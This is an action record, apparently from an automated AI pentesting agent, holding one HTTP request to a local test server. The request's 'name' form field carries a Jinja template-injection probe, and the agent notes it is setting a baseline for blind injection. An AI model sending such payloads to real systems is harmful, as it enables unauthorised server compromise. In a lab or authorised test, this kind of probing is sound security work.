# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 验证纯字符串比较在if条件中是否返回302基线

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 302表示安全字符串比较不触发异常，可作为盲注条件原语","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ","method":"POST","post-params":"name={% if 'a'=='a' %}{{7*7}}{% endif %}\u0026lastname=Doe\u0026email=john@example.com\u0026loan_amount=10000.0\u0026loan_term_months=60\u0026monthly_payment=212.47","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32789/profile"},"human_readable_thought":"验证纯字符串比较在if条件中是否返回302基线","identifier":"test_safe_string_compare_baseline","next_movements":[{"id":"string_compare_blind","op":"doing"}]}
```

